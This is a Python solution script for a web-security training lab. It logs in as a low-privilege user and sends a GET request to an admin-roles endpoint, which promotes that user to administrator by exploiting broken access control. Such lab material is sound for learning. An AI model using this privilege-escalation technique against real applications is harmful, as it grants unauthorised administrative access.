import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

base_url = input("Enter lab URL: ")
# base_url = "https://0a7b0027035d65d68181d9f100ef0073.web-security-academy.net"

session = requests.Session()

login_endpoint = "login"

login_url = urljoin(base_url, login_endpoint)

login_data = {
    "username": "wiener",
    "password": "peter"
}
print("=" * 60)

print("Logging in as wiener")
response = session.post(login_url, data=login_data)
print(f"Status Code: {response.status_code}")

print("=" * 60)

admin_url = '/admin-roles?username=wiener&action=upgrade'

print("Sending GET request to /admin-roles?username=wiener&action=upgrade: ")
response = session.get(urljoin(base_url, admin_url))

soup = BeautifulSoup(response.text, "html.parser")
option = soup.find("option", value="wiener")
text = option.get_text(strip=True)
print(f"Status Code: {response.status_code}")
print(f"Response Text: {text}")

print("=" * 60)

if "wiener (ADMIN)" in response.text:
    print("[+] User promoted successfully")
else:
    print("[-] User promotion failed")

response = session.get(base_url)
# print(response.text)
print("=" * 60)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)